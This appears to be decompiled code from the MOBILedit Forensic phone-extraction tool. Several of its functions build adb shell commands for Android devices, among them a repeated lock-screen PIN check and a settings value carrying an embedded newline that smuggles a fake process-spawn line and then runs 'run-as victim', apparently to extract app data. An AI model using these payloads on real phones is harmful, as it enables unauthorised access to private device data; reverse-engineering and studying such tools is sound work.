        pQVar21 = FUN_140356ab0(local_80);
        ppuVar20 = (undefined **)FUN_14017afb0((longlong *)pQVar21);
        plVar18 = local_78;
        local_190 = ppuVar20;
        if (local_78 != (longlong *)0x0) {
          LOCK();
          plVar19 = local_78 + 1;
          lVar13 = *plVar19;
          *(int *)plVar19 = (int)*plVar19 + -1;
          UNLOCK();
          if ((int)lVar13 == 1) {
            (**(code **)*local_78)(local_78);
            LOCK();
            piVar2 = (int *)((longlong)plVar18 + 0xc);
            iVar11 = *piVar2;
            *piVar2 = *piVar2 + -1;
            UNLOCK();
            ppuVar20 = local_190;
            if (iVar11 == 1) {
              (**(code **)(*plVar18 + 8))(plVar18);
              ppuVar20 = local_190;
            }
          }
        }
      }
      pQVar25 = (QString *)(ppuVar20 + 2);
      bVar10 = operator==((QString *)(local_168 + 2),pQVar25);
      if (!bVar10) goto LAB_1403bfc3f;
      bVar10 = true;
    }
    uVar31 = uVar30;
    if ((uVar30 & 4) != 0) {
      uVar31 = uVar30 & 0xfffffffb;
      local_res20 = (longlong *)(CONCAT44(local_res20._4_4_,uVar30) & 0xfffffffffffffffb);
      if (local_110 != (longlong *)0x0) {
        LOCK();
        plVar18 = local_110 + 1;
        lVar13 = *plVar18;
        *(int *)plVar18 = (int)*plVar18 + -1;
        UNLOCK();
        if ((int)lVar13 == 1) {
          (**(code **)*local_110)();
          LOCK();
          piVar2 = (int *)((longlong)local_110 + 0xc);
          iVar11 = *piVar2;
          *piVar2 = *piVar2 + -1;
          UNLOCK();
          if (iVar11 == 1) {
            (**(code **)(*local_110 + 8))();
          }
        }
      }
    }
    uVar30 = uVar31;
    if ((uVar31 & 2) != 0) {
      uVar30 = uVar31 & 0xfffffffd;
      local_res20 = (longlong *)(CONCAT44(local_res20._4_4_,uVar31) & 0xfffffffffffffffd);
      if (ppuVar26 != (undefined **)0x0) {
        LOCK();
        ppuVar20 = ppuVar26 + 2;
        iVar11 = *(int *)ppuVar20;
        *(int *)ppuVar20 = *(int *)ppuVar20 + -1;
        UNLOCK();
        if (iVar11 == 1) {
          pQVar25 = (QString *)0x1;
          (**(code **)(*ppuVar26 + 0x18))(ppuVar26);
        }
      }
    }
    uVar31 = uVar30;
    if ((uVar30 & 1) != 0) {
      uVar31 = uVar30 & 0xfffffffe;
      local_res20 = (longlong *)(CONCAT44(local_res20._4_4_,uVar30) & 0xfffffffffffffffe);
      if (ppuStack_180 != (undefined **)0x0) {
        LOCK();
        ppuVar20 = ppuStack_180 + 1;
        iVar11 = *(int *)ppuVar20;
        *(int *)ppuVar20 = *(int *)ppuVar20 + -1;
        UNLOCK();
        if (iVar11 == 1) {
          (**(code **)*ppuStack_180)();
          LOCK();
          piVar2 = (int *)((longlong)ppuStack_180 + 0xc);
          iVar11 = *piVar2;
          *piVar2 = *piVar2 + -1;
          UNLOCK();
          if (iVar11 == 1) {
            (**(code **)(*ppuStack_180 + 8))();
          }
        }
      }
    }
    plVar19 = local_148;
    plVar18 = local_178;
    if (bVar10) {
      iVar11 = FUN_140cad8f0(local_178);
      plVar19 = local_148;
      if ((iVar11 - 1U & 0xfffffffb) != 0) {
        if (iVar11 != 2) goto LAB_1403bffde;
        iVar11 = 0;
        goto LAB_1403bfdb0;
      }
      if (local_148 != (longlong *)0x0) {
        LOCK();
        plVar18 = local_148 + 1;
        lVar13 = *plVar18;
        *(int *)plVar18 = (int)*plVar18 + -1;
        UNLOCK();
        if ((int)lVar13 == 1) {
          (**(code **)*local_148)(local_148);
          LOCK();
          piVar2 = (int *)((longlong)plVar19 + 0xc);
          iVar11 = *piVar2;
          *piVar2 = *piVar2 + -1;
          UNLOCK();
          if (iVar11 == 1) {
            (**(code **)(*plVar19 + 8))(plVar19);
          }
        }
      }
      if (ppuVar24 != (undefined **)0x0) {
        LOCK();
        ppuVar5 = ppuVar24 + 1;
        iVar11 = *(int *)ppuVar5;
        *(int *)ppuVar5 = *(int *)ppuVar5 + -1;
        UNLOCK();
        if (iVar11 == 1) {
          (**(code **)*ppuVar24)(ppuVar24);
          LOCK();
          piVar2 = (int *)((longlong)ppuVar24 + 0xc);
          iVar11 = *piVar2;
          *piVar2 = *piVar2 + -1;
          UNLOCK();
          if (iVar11 == 1) {
            (**(code **)(*ppuVar24 + 8))(ppuVar24);
          }
        }
      }
      if (*(int *)local_198 != 0) {
        if (*(int *)local_198 == -1) goto LAB_1403c01f0;
        LOCK();
        iVar11 = *(int *)local_198;
        *(int *)local_198 = *(int *)local_198 + -1;
        UNLOCK();
        if (iVar11 != 1) goto LAB_1403c01f0;
      }
      iVar11 = *(int *)(local_198 + 8);
      pDVar27 = local_198 + ((longlong)*(int *)(local_198 + 0xc) + 2) * 8;
      while (pDVar27 != local_198 + ((longlong)iVar11 + 2) * 8) {
        pDVar27 = pDVar27 + -8;
        pvVar7 = *(void **)pDVar27;
        if (pvVar7 != (void *)0x0) {
          FUN_1401e8870((longlong)pvVar7);
          thunk_FUN_140e3676c(pvVar7);
        }
      }
      QListData::dispose(local_198);
LAB_1403c01f0:
      ppuVar24 = local_140;
      if (local_140 == (undefined **)0x0) {
        return;
      }
      LOCK();
      ppuVar5 = local_140 + 1;
      iVar11 = *(int *)ppuVar5;
      *(int *)ppuVar5 = *(int *)ppuVar5 + -1;
      UNLOCK();
      if (iVar11 != 1) {
        return;
      }
      (**(code **)*local_140)(local_140);
      LOCK();
      piVar2 = (int *)((longlong)ppuVar24 + 0xc);
      iVar11 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar11 != 1) {
        return;
      }
      puVar23 = *ppuVar24;
      goto LAB_1403c0220;
    }
    if (local_148 != (longlong *)0x0) {
      LOCK();
      plVar18 = local_148 + 1;
      lVar13 = *plVar18;
      *(int *)plVar18 = (int)*plVar18 + -1;
      UNLOCK();
      if ((int)lVar13 == 1) {
        (**(code **)*local_148)(local_148);
        LOCK();
        piVar2 = (int *)((longlong)plVar19 + 0xc);
        iVar11 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar11 == 1) {
          (**(code **)(*plVar19 + 8))(plVar19);
        }
      }
    }
    if (ppuVar24 != (undefined **)0x0) {
      LOCK();
      ppuVar20 = ppuVar24 + 1;
      iVar11 = *(int *)ppuVar20;
      *(int *)ppuVar20 = *(int *)ppuVar20 + -1;
      UNLOCK();
      if (iVar11 == 1) {
        (**(code **)*ppuVar24)(ppuVar24);
        LOCK();
        piVar2 = (int *)((longlong)ppuVar24 + 0xc);
        iVar11 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar11 == 1) {
          (**(code **)(*ppuVar24 + 8))(ppuVar24);
        }
      }
    }
  }
  goto LAB_1403c0045;
  while( true ) {
    Sleep(5000);
    QByteArray::~QByteArray(local_150);
    FUN_140301040(&local_168);
    iVar11 = iVar11 + 1;
    plVar18 = local_178;
    if (0xb < iVar11) break;
LAB_1403bfdb0:
    if (*(int *)(param_1[10] + 4) != 0) {
      local_130 = QString::fromAscii_helper("locksettings verify --old %1",0x1c);
      puVar22 = (undefined2 *)QChar::QChar((QChar *)&local_res18,0x20);
      pQVar25 = (QString *)QString::arg((QString *)&local_130,local_e8,param_1 + 10,0,*puVar22);
      puVar14 = FUN_140bba4b0(plVar18,&local_70,0x22,pQVar25);
      FUN_1401191c0((longlong *)*puVar14);
      plVar18 = local_68;
      if (local_68 != (longlong *)0x0) {
        LOCK();
        plVar19 = local_68 + 1;
        lVar13 = *plVar19;
        *(int *)plVar19 = (int)*plVar19 + -1;
        UNLOCK();
        if ((int)lVar13 == 1) {
          (**(code **)*local_68)(local_68);
          LOCK();
          piVar2 = (int *)((longlong)plVar18 + 0xc);
          iVar12 = *piVar2;
          *piVar2 = *piVar2 + -1;
          UNLOCK();
          if (iVar12 == 1) {
            (**(code **)(*plVar18 + 8))(plVar18);
          }
        }
      }
      QString::~QString((QString *)&local_130);
      plVar18 = local_178;
    }
    FUN_140301020(&local_168);
    local_168 = qdrvman::CByteArrayOutputStream::vftable;
    QByteArray::QByteArray(local_150);
    local_128._0_8_ =
         QString::fromAscii_helper
                   ("am start -n com.compelson.mefconnector/com.compelson.connector.MainActivity",
                    0x4b);
    param_4 = (TypeDescriptor *)local_128;
    puVar14 = FUN_140bba5a0(plVar18,&local_60,0x22,(QString *)param_4,&local_168);
    FUN_1401191c0((longlong *)*puVar14);
    plVar18 = local_58;
    if (local_58 != (longlong *)0x0) {
      LOCK();
      plVar19 = local_58 + 1;
      lVar13 = *plVar19;
      *(int *)plVar19 = (int)*plVar19 + -1;
      UNLOCK();
      if ((int)lVar13 == 1) {
        (**(code **)*local_58)(local_58);
        LOCK();
        piVar2 = (int *)((longlong)plVar18 + 0xc);
        iVar12 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar12 == 1) {
          (**(code **)(*plVar18 + 8))(plVar18);
        }
      }
    }
    QByteArray::QByteArray((QByteArray *)(local_128 + 8),local_150);
    pTVar29 = (TypeDescriptor *)0x0;
    iVar12 = QByteArray::indexOf((QByteArray *)(local_128 + 8),"IllegalStateException",0);
    QByteArray::~QByteArray((QByteArray *)(local_128 + 8));
    if (iVar12 == -1) {
      QByteArray::~QByteArray(local_150);
      FUN_140301040(&local_168);
      break;
    }
  }
  ppuVar20 = local_140;
  pQVar15 = DAT_143665618;
  if (local_140 != (undefined **)0x0) {
    LOCK();
    *(int *)(local_140 + 1) = *(int *)(local_140 + 1) + 1;
    UNLOCK();
  }
  local_168 = ppuVar5;
  ppuStack_160 = ppuVar8;
  FUN_14034f010(pQVar15,(longlong *)&local_168);
  Sleep(5000);
  pQVar15 = DAT_143665618;
  if (ppuVar20 != (undefined **)0x0) {
    LOCK();
    ppuVar20 = ppuVar20 + 1;
    *(int *)ppuVar20 = *(int *)ppuVar20 + 1;
    UNLOCK();
  }
  local_168 = ppuVar5;
  ppuStack_160 = ppuVar8;
  FUN_14034f350(pQVar15,(longlong *)&local_168);
LAB_1403bffde:
  plVar18 = local_148;
  if (local_148 != (longlong *)0x0) {
    LOCK();
    plVar19 = local_148 + 1;
    lVar13 = *plVar19;
    *(int *)plVar19 = (int)*plVar19 + -1;
    UNLOCK();
    if ((int)lVar13 == 1) {
      (**(code **)*local_148)(local_148);
      LOCK();
      piVar2 = (int *)((longlong)plVar18 + 0xc);
      iVar11 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar11 == 1) {
        (**(code **)(*plVar18 + 8))(plVar18);
      }
    }
  }
  if (ppuVar24 != (undefined **)0x0) {
    LOCK();
    ppuVar20 = ppuVar24 + 1;
    iVar11 = *(int *)ppuVar20;
    *(int *)ppuVar20 = *(int *)ppuVar20 + -1;
    UNLOCK();
    if (iVar11 == 1) {
      (**(code **)*ppuVar24)(ppuVar24);
      LOCK();
      piVar2 = (int *)((longlong)ppuVar24 + 0xc);
      iVar11 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar11 == 1) {
        (**(code **)(*ppuVar24 + 8))(ppuVar24);
      }
    }
  }
LAB_1403c0045:
  pDVar27 = local_198;
  if (*(int *)local_198 != 0) {
    ppuVar24 = local_140;
    if (*(int *)local_198 == -1) goto LAB_1403bf8e9;
    LOCK();
    iVar11 = *(int *)local_198;
    *(int *)local_198 = *(int *)local_198 + -1;
    UNLOCK();
    if (iVar11 != 1) goto LAB_1403bf8e9;
  }
  pDVar4 = local_198 + ((longlong)*(int *)(local_198 + 8) + 2) * 8;
  pDVar28 = local_198 + ((longlong)*(int *)(local_198 + 0xc) + 2) * 8;
  while (pDVar28 != pDVar4) {
    pDVar28 = pDVar28 + -8;
    pvVar7 = *(void **)pDVar28;
    if (pvVar7 != (void *)0x0) {
      FUN_1401e8870((longlong)pvVar7);
      thunk_FUN_140e3676c(pvVar7);
    }
  }
  QListData::dispose(pDVar27);
  ppuVar24 = local_140;
  goto LAB_1403bf8e9;
}


/* [VA: 0x1403c0250 | MOBILeditForensic.exe.c:606400] */
void FUN_1403c0250(longlong *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  undefined8 *puVar6;
  undefined8 uVar7;
  TypeDescriptor *pTVar8;
  TypeDescriptor *pTVar9;
  QTypedArrayData<> *local_res10 [3];
  undefined8 local_28;
  longlong *local_20;
  
  lVar5 = FUN_140111d50(param_1,param_2,param_3,param_4);
  pTVar9 = &qsources::CDeviceSource::RTTI_Type_Descriptor;
  pTVar8 = &qsources::CSource::RTTI_Type_Descriptor;
  uVar7 = 0;
  lVar5 = __RTDynamicCast(lVar5);
  if (lVar5 != 0) {
    lVar5 = FUN_140111d50(param_1,uVar7,pTVar8,pTVar9);
    local_res10[0] =
         QString::fromAscii_helper("settings delete global hidden_api_blacklist_exemptions",0x36);
    puVar6 = FUN_140bba4b0(lVar5,&local_28,0x22,(QString *)local_res10);
    FUN_1401191c0((longlong *)*puVar6);
    if (local_20 != (longlong *)0x0) {
      LOCK();
      plVar4 = local_20 + 1;
      lVar5 = *plVar4;
      *(int *)plVar4 = (int)*plVar4 + -1;
      UNLOCK();
      if ((int)lVar5 == 1) {
        (**(code **)*local_20)(local_20);
        LOCK();
        piVar1 = (int *)((longlong)local_20 + 0xc);
        iVar3 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar3 == 1) {
          (**(code **)(*local_20 + 8))(local_20);
        }
      }
    }
  }
  plVar4 = (longlong *)param_1[1];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar4 + 1;
    lVar5 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x1403c0340 | MOBILeditForensic.exe.c:606470] */
QString * FUN_1403c0340(longlong *param_1,QString *param_2,QString *param_3)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong lVar4;
  QString *pQVar5;
  undefined8 *puVar6;
  QString *local_res10;
  undefined8 local_40;
  longlong *local_38;
  undefined **local_30 [3];
  QByteArray local_18 [16];
  
  local_res10 = param_2;
  FUN_140301020(local_30);
  local_30[0] = qdrvman::CByteArrayOutputStream::vftable;
  QByteArray::QByteArray(local_18);
  lVar4 = FUN_140399190(param_1);
  pQVar5 = (QString *)QString::QString((QString *)&local_res10,param_3);
  puVar6 = FUN_140bba5a0(lVar4,&local_40,0x22,pQVar5,local_30);
  FUN_1401191c0((longlong *)*puVar6);
  if (local_38 != (longlong *)0x0) {
    LOCK();
    plVar1 = local_38 + 1;
    lVar4 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar4 == 1) {
      (**(code **)*local_38)(local_38);
      LOCK();
      piVar2 = (int *)((longlong)local_38 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*local_38 + 8))(local_38);
      }
    }
  }
  QByteArray::QByteArray((QByteArray *)&local_res10,local_18);
  QString::QString(param_2,(QByteArray *)&local_res10);
  QByteArray::~QByteArray((QByteArray *)&local_res10);
  QByteArray::~QByteArray(local_18);
  FUN_140301040(local_30);
  return param_2;
}


/* [VA: 0x1403c0460 | MOBILeditForensic.exe.c:606521] */
ulonglong FUN_1403c0460(longlong param_1,QString *param_2,undefined8 param_3)

{
  uint *puVar1;
  longlong *plVar2;
  uint uVar3;
  int iVar4;
  longlong *plVar5;
  bool bVar6;
  char cVar7;
  ulonglong in_RAX;
  undefined7 extraout_var;
  undefined7 extraout_var_00;
  longlong lVar8;
  undefined2 *puVar9;
  QString *pQVar10;
  QByteArray *pQVar11;
  undefined8 *puVar12;
  ulonglong uVar13;
  longlong *plVar14;
  longlong lVar15;
  longlong lVar16;
  QTypedArrayData<> *local_res8;
  QTypedArrayData<> *local_res20;
  undefined2 uVar17;
  longlong *local_88;
  undefined1 local_80 [8];
  QString local_78 [8];
  longlong *local_70;
  undefined8 local_68;
  longlong *local_60;
  undefined1 *local_48;
  undefined8 local_40 [5];
  
  lVar8 = *(longlong *)(*(longlong *)(*(longlong *)(param_1 + 8) + 0x20) + 0x10);
  if (lVar8 != 0) {
    lVar16 = 0;
    do {
      bVar6 = operator<((QString *)(lVar8 + 0x18),param_2);
      in_RAX = CONCAT71(extraout_var,bVar6);
      if (bVar6) {
        lVar15 = *(longlong *)(lVar8 + 0x10);
      }
      else {
        lVar15 = *(longlong *)(lVar8 + 8);
        lVar16 = lVar8;
      }
      lVar8 = lVar15;
    } while (lVar15 != 0);
    if (lVar16 != 0) {
      bVar6 = operator<(param_2,(QString *)(lVar16 + 0x18));
      in_RAX = CONCAT71(extraout_var_00,bVar6);
      if ((!bVar6) && (iVar4 = *(int *)(lVar16 + 0x20), 9999 < iVar4)) {
        lVar8 = FUN_140399190(*(longlong **)(param_1 + 8));
        plVar5 = *(longlong **)(lVar8 + 0x48);
        if (plVar5 != (longlong *)0x0) {
          LOCK();
          *(int *)(plVar5 + 2) = (int)plVar5[2] + 1;
          UNLOCK();
        }
        local_70 = plVar5;
        cVar7 = FUN_14010b2b0((longlong *)&local_70);
        if (cVar7 != '\0') {
          lVar8 = FUN_140399190(*(longlong **)(param_1 + 8));
          local_res20 = QString::fromAscii_helper
                                  ("-i \"@null\nvictim %1 1 /data/user/0 :targetSdkVersion=28 none 0 0 1 @null\""
                                   ,0x49);
          puVar9 = (undefined2 *)QChar::QChar((QChar *)&local_res8,0x20);
          uVar17 = 0;
          pQVar10 = (QString *)QString::arg((QString *)&local_res20,local_80,iVar4,0,10,*puVar9);
          FUN_140bd9760(lVar8,(QByteArray *)(param_1 + 0x18),pQVar10);
          QString::~QString((QString *)&local_res20);
          local_48 = local_80;
          local_res20 = QString::fromAscii_helper("run-as victim %1\n",0x11);
          puVar9 = (undefined2 *)QChar::QChar((QChar *)&local_res8,0x20);
          pQVar10 = (QString *)
                    QString::arg((QString *)&local_res20,local_78,param_3,0,CONCAT22(uVar17,*puVar9)
                                );
          pQVar11 = (QByteArray *)QString::toUtf8(pQVar10);
          plVar14 = plVar5;
          if (plVar5 == (longlong *)0x0) {
            plVar14 = FUN_140344f90(&local_88);
            plVar14 = (longlong *)FUN_140111c70(plVar14);
            if (local_88 != (longlong *)0x0) {
              LOCK();
              plVar2 = local_88 + 2;
              lVar8 = *plVar2;
              *(int *)plVar2 = (int)*plVar2 + -1;
              UNLOCK();
              if (((int)lVar8 == 1) && (local_88 != (longlong *)0x0)) {
                (**(code **)(*local_88 + 0x18))(local_88,1);
              }
            }
          }
          puVar12 = FUN_140344b60(plVar14,&local_68);
          FUN_140348040(puVar12,0xa00000d,0,pQVar11);
          QString::~QString(local_78);
          QString::~QString((QString *)&local_res20);
          lVar8 = FUN_140399190(*(longlong **)(param_1 + 8));
          local_res8 = QString::fromAscii_helper("com.compelson.downgradetest",0x1b);
          puVar12 = FUN_140bba4b0(lVar8,&local_68,0x16,(QString *)&local_res8);
          uVar13 = (**(code **)(*(longlong *)*puVar12 + 0xa8))();
          if (local_60 != (longlong *)0x0) {
            LOCK();
            puVar1 = (uint *)(local_60 + 1);
            uVar3 = *puVar1;
            uVar13 = (ulonglong)uVar3;
            *puVar1 = *puVar1 - 1;
            UNLOCK();
            if (uVar3 == 1) {
              (**(code **)*local_60)(local_60);
              LOCK();
              puVar1 = (uint *)((longlong)local_60 + 0xc);
              uVar3 = *puVar1;
              uVar13 = (ulonglong)uVar3;
              *puVar1 = *puVar1 - 1;
              UNLOCK();
              if (uVar3 == 1) {
                uVar13 = (**(code **)(*local_60 + 8))(local_60);
              }
            }
          }
          if (plVar5 != (longlong *)0x0) {
            LOCK();
            plVar14 = plVar5 + 2;
            lVar8 = *plVar14;
            *(int *)plVar14 = (int)*plVar14 + -1;
            UNLOCK();
            if ((int)lVar8 == 1) {
              uVar13 = (**(code **)(*plVar5 + 0x18))(plVar5,1);
            }
          }
          return CONCAT71((int7)(uVar13 >> 8),1);
        }
        QString::QString((QString *)&local_res8,"No device for command");
        FUN_14010a2a0(local_40,(QString *)&local_res8);
                    // WARNING: Subroutine does not return
        _CxxThrowException(local_40,(ThrowInfo *)&DAT_1434a1fe0);
      }
    }
  }
  return in_RAX & 0xffffffffffffff00;
}


/* [VA: 0x1403c07a0 | MOBILeditForensic.exe.c:606667] */
ulonglong FUN_1403c07a0(longlong *param_1,QString *param_2,QString *param_3)

{
  longlong *plVar1;
  undefined2 uVar2;
  longlong *plVar3;
  char cVar4;
  ulonglong extraout_RAX;
  ulonglong uVar5;
  undefined2 *puVar6;
  undefined8 uVar7;
  QString *pQVar8;
  longlong lVar9;
  QByteArray *pQVar10;
  undefined8 *puVar11;
  undefined8 extraout_RAX_00;
  longlong *plVar12;
  QChar local_res20 [8];
  longlong local_78;
  QTypedArrayData<> *local_70;
  longlong *local_68;
  longlong *local_60;
  QString local_58 [16];
  QChar *local_48;
  undefined8 local_30 [5];
  
  FUN_1403bd710((longlong)param_1,(QString *)&local_78,param_2,param_3);
  if (*(int *)(local_78 + 4) == 0) {
    QString::~QString((QString *)&local_78);
    uVar5 = extraout_RAX & 0xffffffffffffff00;
  }
  else {
    local_70 = QString::fromAscii_helper
                         ("settings put global hidden_api_blacklist_exemptions \"%1\"\nsettings delete global hidden_api_blacklist_exemptions\nam force-stop com.android.settings\nam start -a android.settings.SETTINGS\nexit\n"
                          ,0xbe);
    puVar6 = (undefined2 *)QChar::QChar(local_res20,0x20);
    uVar2 = *puVar6;
    uVar7 = (**(code **)(*param_1 + 0x40))(param_1,&local_60,&local_78);
    pQVar8 = (QString *)QString::arg((QString *)&local_70,local_58,uVar7,0,uVar2);
    QString::operator=((QString *)&local_78,pQVar8);
    QString::~QString(local_58);
    QString::~QString((QString *)&local_60);
    QString::~QString((QString *)&local_70);
    lVar9 = FUN_140399190((longlong *)param_1[1]);
    plVar3 = *(longlong **)(lVar9 + 0x48);
    if (plVar3 != (longlong *)0x0) {
      LOCK();
      *(int *)(plVar3 + 2) = (int)plVar3[2] + 1;
      UNLOCK();
    }
    local_60 = plVar3;
    cVar4 = FUN_14010b2b0((longlong *)&local_60);
    if (cVar4 == '\0') {
      QString::QString((QString *)local_res20,"No device for command");
      FUN_14010a2a0(local_30,(QString *)local_res20);
                    // WARNING: Subroutine does not return
      _CxxThrowException(local_30,(ThrowInfo *)&DAT_1434a1fe0);
    }
    *(int *)(param_1 + 4) = (int)param_1[4] + 1;
    local_48 = local_res20;
    pQVar10 = (QByteArray *)QString::toUtf8((QString *)&local_78);
    plVar12 = plVar3;
    if (plVar3 == (longlong *)0x0) {
      plVar12 = FUN_140344f90(&local_68);
      plVar12 = (longlong *)FUN_140111c70(plVar12);
      if (local_68 != (longlong *)0x0) {
        LOCK();
        plVar1 = local_68 + 2;
        lVar9 = *plVar1;
        *(int *)plVar1 = (int)*plVar1 + -1;
        UNLOCK();
        if (((int)lVar9 == 1) && (local_68 != (longlong *)0x0)) {
          (**(code **)(*local_68 + 0x18))(local_68,1);
        }
      }
    }
    puVar11 = FUN_140344b60(plVar12,(undefined8 *)local_58);
    FUN_140348040(puVar11,0xa00000d,0,pQVar10);
    if (plVar3 != (longlong *)0x0) {
      LOCK();
      plVar12 = plVar3 + 2;
      lVar9 = *plVar12;
      *(int *)plVar12 = (int)*plVar12 + -1;
      UNLOCK();
      if ((int)lVar9 == 1) {
        (**(code **)(*plVar3 + 0x18))(plVar3,1);
      }
    }
    QString::~QString((QString *)&local_78);
    uVar5 = CONCAT71((int7)((ulonglong)extraout_RAX_00 >> 8),1);
  }
  return uVar5;
}


/* [VA: 0x1403c09d0 | MOBILeditForensic.exe.c:606763] */
undefined8 FUN_1403c09d0(longlong param_1,QString *param_2)

{
  bool bVar1;
  undefined7 extraout_var;
  undefined7 extraout_var_00;
  longlong lVar2;
  longlong lVar3;
  longlong lVar4;
  int iVar5;
  longlong lVar6;
  
  lVar2 = *(longlong *)(param_1 + 8);
  lVar3 = *(longlong *)(*(longlong *)(lVar2 + 0x20) + 0x10);
  iVar5 = 0;
  if (lVar3 != 0) {
    lVar6 = 0;
    do {
      bVar1 = operator<((QString *)(lVar3 + 0x18),param_2);
      lVar2 = CONCAT71(extraout_var,bVar1);
      if (bVar1) {
        lVar4 = *(longlong *)(lVar3 + 0x10);
      }
      else {
        lVar4 = *(longlong *)(lVar3 + 8);
        lVar6 = lVar3;
      }
      lVar3 = lVar4;
    } while (lVar4 != 0);
    if (lVar6 != 0) {
      bVar1 = operator<(param_2,(QString *)(lVar6 + 0x18));
      lVar2 = CONCAT71(extraout_var_00,bVar1);
      iVar5 = 0;
      if (!bVar1) {
        iVar5 = *(int *)(lVar6 + 0x20);
      }
    }
  }
  return CONCAT71((int7)((ulonglong)lVar2 >> 8),9999 < iVar5);
}


/* [VA: 0x1403c0a60 | MOBILeditForensic.exe.c:606806] */
undefined8 FUN_1403c0a60(longlong param_1,QString *param_2)

{
  bool bVar1;
  undefined7 extraout_var;
  undefined7 extraout_var_00;
  longlong lVar2;
  longlong lVar3;
  longlong lVar4;
  int iVar5;
  longlong lVar6;
  
  lVar2 = *(longlong *)(param_1 + 8);
  lVar3 = *(longlong *)(*(longlong *)(lVar2 + 0x20) + 0x10);
  iVar5 = 0;
  if (lVar3 != 0) {
    lVar6 = 0;
    do {
      bVar1 = operator<((QString *)(lVar3 + 0x18),param_2);
      lVar2 = CONCAT71(extraout_var,bVar1);
      if (bVar1) {
        lVar4 = *(longlong *)(lVar3 + 0x10);
      }
      else {
        lVar4 = *(longlong *)(lVar3 + 8);
        lVar6 = lVar3;
      }
      lVar3 = lVar4;
    } while (lVar4 != 0);
    if (lVar6 != 0) {
      bVar1 = operator<(param_2,(QString *)(lVar6 + 0x18));
      lVar2 = CONCAT71(extraout_var_00,bVar1);
      iVar5 = 0;
      if (!bVar1) {
        iVar5 = *(int *)(lVar6 + 0x20);
      }
    }
  }
  return CONCAT71((int7)((ulonglong)lVar2 >> 8),9999 < iVar5);
}


/* [VA: 0x1403c0af0 | MOBILeditForensic.exe.c:606849] */
undefined1 FUN_1403c0af0(void)

{
  return 1;
}


/* [VA: 0x1403c0b00 | MOBILeditForensic.exe.c:606857] */
undefined8 FUN_1403c0b00(longlong param_1,QString *param_2)

{
  bool bVar1;
  undefined7 extraout_var;
  undefined7 extraout_var_00;
  longlong lVar2;
  longlong lVar3;
  longlong lVar4;
  int iVar5;
  longlong lVar6;
  
  lVar2 = *(longlong *)(param_1 + 8);
  lVar3 = *(longlong *)(*(longlong *)(lVar2 + 0x20) + 0x10);
  iVar5 = 0;
  if (lVar3 != 0) {
    lVar6 = 0;
    do {
      bVar1 = operator<((QString *)(lVar3 + 0x18),param_2);
      lVar2 = CONCAT71(extraout_var,bVar1);
      if (bVar1) {
        lVar4 = *(longlong *)(lVar3 + 0x10);
      }
      else {
        lVar4 = *(longlong *)(lVar3 + 8);
        lVar6 = lVar3;
      }
      lVar3 = lVar4;
    } while (lVar4 != 0);
    if (lVar6 != 0) {
      bVar1 = operator<(param_2,(QString *)(lVar6 + 0x18));
      lVar2 = CONCAT71(extraout_var_00,bVar1);
      iVar5 = 0;
      if (!bVar1) {
        iVar5 = *(int *)(lVar6 + 0x20);
      }
    }
  }
  return CONCAT71((int7)((ulonglong)lVar2 >> 8),iVar5 < 10000);
}


/* [VA: 0x1403c0b90 | MOBILeditForensic.exe.c:606900] */
ulonglong FUN_1403c0b90(longlong param_1,longlong *param_2,int param_3)

{
  int iVar1;
  longlong lVar2;
  bool bVar3;
  __int64 _Var4;
  undefined8 extraout_RAX;
  longlong lVar5;
  undefined8 *puVar6;
  QTextStream *pQVar7;
  QByteArray *pQVar8;
  uint uVar9;
  uint local_res20;
  undefined4 uStackX_24;
  QByteArray local_118 [8];
  QByteArray local_110 [8];
  QTypedArrayData<> *local_108;
  QTypedArrayData<> *local_100;
  QString local_f8 [8];
  QTypedArrayData<> *local_f0;
  undefined **local_e8;
  longlong local_e0;
  QChar *pQStack_d8;
  QByteArray local_d0 [8];
  undefined8 local_c8;
  undefined8 uStack_c0;
  longlong local_b8;
  QChar *pQStack_b0;
  longlong local_a8;
  QChar *pQStack_a0;
  longlong local_98;
  QChar *pQStack_90;
  undefined1 *local_88;
  undefined ***local_80;
  undefined8 local_78;
  longlong local_68;
  QChar *pQStack_60;
  undefined1 local_58 [8];
  longlong local_50;
  QChar *pQStack_48;
  
  uVar9 = 0;
  local_res20 = 0;
  local_c8 = 0x8000000000000000;
  uStack_c0 = 0x8000000000000000;
  QElapsedTimer::start((QElapsedTimer *)&local_c8);
  do {
    _Var4 = QElapsedTimer::elapsed((QElapsedTimer *)&local_c8);
    if (param_3 <= _Var4) {
      lVar5 = FUN_1400e1f80();
      puVar6 = FUN_140565240(lVar5,(undefined8 *)&local_res20,2,
                             "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                             ,0x213);
      pQVar7 = QTextStream::operator<<((QTextStream *)*puVar6,"Read status timeout: ");
      pQVar7 = QTextStream::operator<<
                         (pQVar7,(QByteArray *)(*param_2 + *(longlong *)(*param_2 + 0x10)));
      puVar6 = (undefined8 *)CONCAT44(uStackX_24,local_res20);
      if (puVar6 != (undefined8 *)0x0) {
        pQVar7 = (QTextStream *)(**(code **)*puVar6)(puVar6,1);
      }
